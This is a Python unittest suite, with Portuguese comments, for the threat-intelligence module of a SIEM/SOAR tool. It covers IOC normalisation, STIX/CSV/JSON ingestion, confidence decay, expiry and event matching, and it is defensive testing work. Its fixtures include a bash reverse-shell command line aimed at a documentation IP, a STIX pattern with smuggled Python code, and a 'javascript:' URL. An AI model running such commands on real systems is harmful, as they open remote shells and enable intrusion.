#!/usr/bin/env python3
"""Testes CTI — IOC STIX-like/CSV/JSON, dedupe, confiança, expiração, match.

Relógio fixo (determinístico), IPs de documentação RFC 5737, domínios
.invalid, zero rede. Rode: python3 -m unittest discover -s tests -v
"""
import json
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from siem_soar import Engine, Event, IndicatorStore  # noqa: E402
from siem_soar.cti import CtiError, normalize_value, parse_confidence  # noqa: E402

BASE = datetime(2026, 12, 25, 21, 0, tzinfo=timezone.utc)
SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
ROOT = Path(__file__).resolve().parents[1]


def store(**kw):
    """IndicatorStore nova (kwargs repassados ao construtor)."""
    return IndicatorStore(**kw)


def add(s, type_, value, conf=90, source="feed-a", **extra):
    """Adiciona um IOC ao store `s` no relógio fixo BASE."""
    return s.add_record({"type": type_, "value": value, "confidence": conf,
                         "source": source, **extra}, now=BASE)


class TestNormalizacao(unittest.TestCase):
    """Normalização/inferência de tipo, defang, URL e confiança."""
    def test_tipos_e_inferencia(self):
        self.assertEqual(normalize_value("", "203.0.113.10"), ("ipv4", "203.0.113.10"))
        self.assertEqual(normalize_value("ip", "2001:DB8::1"), ("ipv6", "2001:db8::1"))
        self.assertEqual(normalize_value("", SHA256.upper()), ("sha256", SHA256))
        self.assertEqual(normalize_value("", "EVIL.Example.INVALID."),
                         ("domain", "evil.example.invalid"))
        self.assertEqual(normalize_value("cidr", "203.0.113.99/24"),
                         ("ipv4-cidr", "203.0.113.0/24"))

    def test_defang(self):
        self.assertEqual(
            normalize_value("url", "hxxp://evil[.]example[.]invalid/x"),
            ("url", "http://evil.example.invalid/x"))
        self.assertEqual(normalize_value("email", "phish[@]evil.example.invalid"),
                         ("email", "phish@evil.example.invalid"))

    def test_url_normaliza_e_recusa_credencial(self):
        self.assertEqual(normalize_value("url", "HTTPS://EVIL.example.invalid:443/a#frag"),
                         ("url", "https://evil.example.invalid/a"))
        for bad in ("ftp://evil.example.invalid/", "https://user:pass@evil.example.invalid/",
                    "https://evil.example.invalid:99999/", "javascript:alert(1)"):
            with self.assertRaises(CtiError, msg=bad):
                normalize_value("url", bad)

    def test_invalidos_rejeitados(self):
        for type_, value in (("ipv4", "999.1.1.1"), ("ipv4", "0.0.0.0"),
                             ("ipv6", "203.0.113.1"), ("domain", "sem-tld"),
                             ("domain", "203.0.113.1"), ("domain", "-bad.example.invalid"),
                             ("sha256", "abcd"), ("md5", "z" * 32),
                             ("ipv4-cidr", "0.0.0.0/0"), ("desconhecido", "x"),
                             ("domain", ""), ("domain", "a" * 3000)):
            with self.assertRaises(CtiError, msg=f"{type_}={value}"):
                normalize_value(type_, value)

    def test_confianca_fracao_percentual_e_fora_da_faixa(self):
        self.assertEqual(parse_confidence(0.85), 85)
        self.assertEqual(parse_confidence("90%"), 90)
        self.assertEqual(parse_confidence(None), 50)
        for bad in (-1, 101, "alta", True, float("nan")):
            with self.assertRaises(CtiError):
                parse_confidence(bad)


class TestIngestao(unittest.TestCase):
    """Ingestão JSON/JSONL/CSV/STIX, quarentena e recusa de URL (sem rede)."""
    def test_json_lista_e_quarentena(self):
        s = store()
        r = s.ingest_json([
            {"type": "ipv4", "value": "203.0.113.10", "confidence": 90},
            {"type": "ipv4", "value": "999.0.0.1"},
            "não-objeto",
            {"value": "evil.example.invalid", "confidence": 0.8},
        ], source="feed-a", now=BASE)
        self.assertEqual((r.accepted, r.rejected, len(s)), (2, 2, 2))
        self.assertEqual(len(r.errors), 2)

    def test_jsonl_texto_com_linha_quebrada(self):
        s = store()
        r = s.ingest_json('{"type":"ipv4","value":"203.0.113.1"}\n{quebrado\n'
                          '{"type":"domain","value":"evil.example.invalid"}\n',
                          now=BASE)
        self.assertEqual((r.accepted, r.rejected), (2, 1))

    def test_csv_virgula_e_ponto_e_virgula(self):
        s = store()
        r = s.ingest_csv("type,value,confidence,source,tags\n"
                         "ipv4,203.0.113.10,90,feed-a,c2;scan\n"
                         "domain,evil.example.invalid,80,feed-a,phishing\n", now=BASE)
        self.assertEqual(r.accepted, 2)
        self.assertEqual(s.get("ipv4", "203.0.113.10").tags, ["c2", "scan"])
        s2 = store()
        r2 = s2.ingest_csv("type;value;confidence\nipv4;198.51.100.7;88\n", now=BASE)
        self.assertEqual(r2.accepted, 1)

    def test_stix_bundle_pattern_in_sco_e_contexto(self):
        s = store()
        r = s.ingest_stix({"type": "bundle", "objects": [
            {"type": "indicator", "id": "indicator--1", "confidence": 85,
             "pattern": "[ipv4-addr:value = '192.0.2.55']",
             "valid_from": "2026-12-01T00:00:00Z", "labels": ["c2"]},
            {"type": "indicator", "id": "indicator--2", "confidence": 80,
             "pattern": "[domain-name:value IN ('c2.example.invalid',"
                        " 'drop.example.invalid')]"},
            {"type": "file", "hashes": {"SHA-256": SHA256}},
            {"type": "url", "value": "https://evil.example.invalid/p"},
            {"type": "malware", "name": "contexto ignorado"},
            {"type": "indicator", "pattern": "[process:name = 'x']"},
        ]}, now=BASE)
        self.assertEqual((r.accepted, r.rejected, len(s)), (5, 1, 5))
        self.assertEqual(s.get("ipv4", "192.0.2.55").tags, ["c2"])

    def test_stix_pattern_hostil_nao_executa_nem_quebra(self):
        s = store()
        r = s.ingest_stix([{"type": "indicator",
                            "pattern": "[ipv4-addr:value = '1.2.3.4']; __import__('os')"}],
                          now=BASE)
        # extrai só o IOC válido do pattern; o resto é texto ignorado
        self.assertEqual((r.accepted, len(s)), (1, 1))

    def test_exemplos_do_repo(self):
        s = store()
        total = 0
        for name in ("iocs.json", "iocs.csv", "iocs-stix.json"):
            total += s.load_file(ROOT / "exemplos" / name, now=BASE).accepted
        self.assertGreaterEqual(total, 8)
        self.assertIsNotNone(s.lookup("ipv4", "203.0.113.10", at=BASE))

    def test_load_file_recusa_url_sem_rede(self):
        with self.assertRaises(CtiError):
            store().load_file("https://feed.example.invalid/iocs.json")

    def test_strict_levanta(self):
        with self.assertRaises(CtiError):
            store().ingest_json([{"type": "ipv4", "value": "999.0.0.1"}],
                                now=BASE, strict=True)


class TestDedupeConfiancaExpiracao(unittest.TestCase):
    """Dedupe por fonte, expiração/TTL, decaimento, allowlist e export round-trip."""
    def test_dedupe_mesma_fonte_idempotente_fontes_somam(self):
        s = store()
        add(s, "ipv4", "203.0.113.10", conf=50, source="feed-a")
        add(s, "ipv4", "203.0.113.10", conf=50, source="feed-a")  # reingestão
        ind = s.get("ipv4", "203.0.113.10")
        self.assertEqual((len(s), ind.confidence), (1, 50))
        add(s, "ipv4", "203.0.113.10", conf=50, source="feed-b")
        self.assertEqual(ind.confidence, 75)  # OU probabilístico
        self.assertEqual(ind.sources, ["feed-a", "feed-b"])

    def test_dedupe_normaliza_antes(self):
        s = store()
        add(s, "domain", "EVIL.example.invalid.")
        r = s.ingest_json([{"type": "domain", "value": "evil.example.invalid"}],
                          source="feed-b", now=BASE)
        self.assertEqual((len(s), r.merged), (1, 1))

    def test_expiracao_valid_until_e_ttl_padrao(self):
        s = store()
        add(s, "ipv4", "203.0.113.10", valid_until="2026-12-26T00:00:00Z")
        add(s, "domain", "evil.example.invalid")  # TTL padrão 90 dias
        self.assertIsNotNone(s.lookup("ipv4", "203.0.113.10", at=BASE))
        depois = BASE + timedelta(days=2)
        self.assertIsNone(s.lookup("ipv4", "203.0.113.10", at=depois))
        self.assertIsNotNone(s.lookup("domain", "evil.example.invalid",
                                      at=BASE + timedelta(days=60)))
        # aos 80d ainda não expirou (TTL 90d), mas o decaimento já
        # derrubou a confiança efetiva abaixo do limiar de match
        ind = s.get("domain", "evil.example.invalid")
        self.assertTrue(ind.is_active(BASE + timedelta(days=80)))
        self.assertLess(ind.effective_confidence(BASE + timedelta(days=80)), 50)
        self.assertEqual(s.purge_expired(depois), 1)
        self.assertEqual(len(s), 1)

    def test_ainda_nao_valido_revogado_e_limiar(self):
        s = store(min_confidence=60)
        add(s, "ipv4", "203.0.113.1", valid_from="2027-01-01T00:00:00Z")
        add(s, "ipv4", "203.0.113.2")
        add(s, "ipv4", "203.0.113.3", conf=40)  # abaixo do limiar
        self.assertIsNone(s.lookup("ipv4", "203.0.113.1", at=BASE))
        self.assertIsNone(s.lookup("ipv4", "203.0.113.3", at=BASE))
        self.assertTrue(s.revoke("ipv4", "203.0.113.2"))
        self.assertIsNone(s.lookup("ipv4", "203.0.113.2", at=BASE))

    def test_decaimento_confianca(self):
        s = store()
        add(s, "ipv4", "203.0.113.10", conf=100)  # meia-vida IP = 30d
        ind = s.get("ipv4", "203.0.113.10")
        self.assertEqual(ind.effective_confidence(BASE), 100)
        self.assertEqual(ind.effective_confidence(BASE + timedelta(days=30)), 50)
        # aos 31d expirou pelo TTL padrão e já não casa
        self.assertIsNone(s.lookup("ipv4", "203.0.113.10",
                                   at=BASE + timedelta(days=31)))

    def test_allowlist_vence_ioc_e_pai_protege_subdominio(self):
        s = store()
        add(s, "domain", "example.invalid")
        add(s, "ipv4", "203.0.113.10")
        s.add_allowlist("domain", "interno.example.invalid")
        s.add_allowlist("ipv4", "203.0.113.10")
        self.assertEqual(s.match_event(
            {"dns.question.name": "interno.example.invalid",
             "source.ip": "203.0.113.10"}, at=BASE), [])
        self.assertEqual(len(s.match_event(
            {"dns.question.name": "outro.example.invalid"}, at=BASE)), 1)

    def test_export_roundtrip(self):
        s = store()
        add(s, "ipv4", "203.0.113.10", conf=90, tags=["c2"])
        s2 = store()
        r = s2.ingest_json(s.export_json(), now=BASE)
        self.assertEqual(r.accepted, 1)
        self.assertEqual(s2.get("ipv4", "203.0.113.10").confidence, 90)


class TestMatchEventos(unittest.TestCase):
    """Match de IOCs em eventos/alerta, enrich, Engine opt-in e CLI de IOCs."""
    def setUp(self):
        """Prepara store sintética com IOCs de match."""
        self.s = store()
        add(self.s, "ipv4", "203.0.113.10", conf=90)
        add(self.s, "domain", "evil.example.invalid", conf=85)
        add(self.s, "domain", "*.wild.example.invalid", conf=80)
        add(self.s, "ipv4-cidr", "198.51.100.0/24", conf=70)
        add(self.s, "url", "https://evil.example.invalid/payload", conf=95)
        add(self.s, "sha256", SHA256, conf=95)
        add(self.s, "email", "phish@evil.example.invalid", conf=75)

    def test_match_ip_dominio_subdominio_curinga_cidr(self):
        m = self.s.match_event({"source": {"ip": "203.0.113.10"}}, at=BASE)
        self.assertEqual([(x.indicator.type, x.field) for x in m],
                         [("ipv4", "source.ip")])
        m = self.s.match_event({"dns.question.name": "c2.evil.example.invalid"}, at=BASE)
        self.assertEqual(m[0].match_kind, "domain_suffix")
        m = self.s.match_event({"dns.question.name": "a.wild.example.invalid"}, at=BASE)
        self.assertEqual(m[0].match_kind, "wildcard")
        m = self.s.match_event({"destination.ip": "198.51.100.77"}, at=BASE)
        self.assertEqual(m[0].match_kind, "cidr")

    def test_match_url_hash_email_sem_duplicar(self):
        # URL casa exata e o host casa domínio: 2 IOCs distintos, sem repetir
        m = self.s.match_event(
            {"url.full": "https://evil.example.invalid/payload",
             "file.hash.sha256": SHA256.upper(),
             "user.email": "Phish@evil.example.invalid",
             "source.ip": "203.0.113.10", "destination.ip": "203.0.113.10"},
            at=BASE)
        self.assertEqual({x.indicator.type for x in m},
                         {"url", "domain", "sha256", "email", "ipv4"})
        self.assertEqual(len(m), 5)

    def test_match_texto_livre_command_line(self):
        m = self.s.match_event(
            {"process.command_line": "bash -i >& /dev/tcp/203.0.113.10/4444 0>&1"},
            at=BASE)
        self.assertEqual([x.indicator.value for x in m], ["203.0.113.10"])
        self.assertEqual(self.s.match_event(
            {"process.command_line": "curl https://example.invalid/ok"},
            at=BASE), [])

    def test_evento_limpo_e_expirado_nao_casa(self):
        self.assertEqual(self.s.match_event({"source.ip": "192.0.2.1"}, at=BASE), [])
        self.assertEqual(self.s.match_event(
            {"source.ip": "203.0.113.10"}, at=BASE + timedelta(days=60)), [])

    def test_enrich_e_alerta(self):
        event = Event.from_dict({"@timestamp": BASE.isoformat(),
                                 "source.ip": "203.0.113.10",
                                 "user.name": "alice"})
        matches = self.s.enrich_event(event)
        self.assertEqual(event.fields["threat.matches"], 1)
        alert = matches[0].alert_for(event)
        self.assertEqual((alert.rule_id, alert.kind, alert.severity),
                         ("CTI-001", "cti", "critical"))  # conf 90

    def test_engine_opt_in_sem_quebrar_padrao(self):
        event = Event.from_dict({"@timestamp": BASE.isoformat(),
                                 "source.ip": "203.0.113.10"})
        sem_cti = Engine([], []).process(event)
        self.assertEqual((sem_cti["alerts"], sem_cti["cti_matches"]), ([], []))
        com_cti = Engine([], [], cti_store=self.s).process(
            Event.from_dict({"@timestamp": BASE.isoformat(),
                             "source.ip": "203.0.113.10"}))
        self.assertEqual([a["rule_id"] for a in com_cti["alerts"]], ["CTI-001"])
        self.assertEqual(len(com_cti["cti_matches"]), 1)

    def test_cli_iocs_ponta_a_ponta(self):
        import subprocess
        with tempfile.TemporaryDirectory() as tmp:
            out = subprocess.run(
                [sys.executable, "-m", "siem_soar", "--regras", str(ROOT / "regras"),
                 "--playbooks", str(ROOT / "playbooks"),
                 "--eventos", str(ROOT / "exemplos" / "eventos.jsonl"),
                 "--iocs", str(ROOT / "exemplos" / "iocs.json"),
                 "--saida", tmp],
                cwd=ROOT, env={"PYTHONPATH": str(ROOT / "src"), "PATH": "/usr/bin:/bin"},
                capture_output=True, text=True, timeout=60)
        self.assertEqual(out.returncode, 0, out.stderr)
        summary = json.loads(out.stdout)
        self.assertEqual(summary["cti_ingest"][0]["accepted"], 4)
        self.assertTrue(any(a["rule_id"] == "CTI-001" for a in summary["alertas"]))
        self.assertTrue(summary["cti_matches"])


if __name__ == "__main__":
    unittest.main()
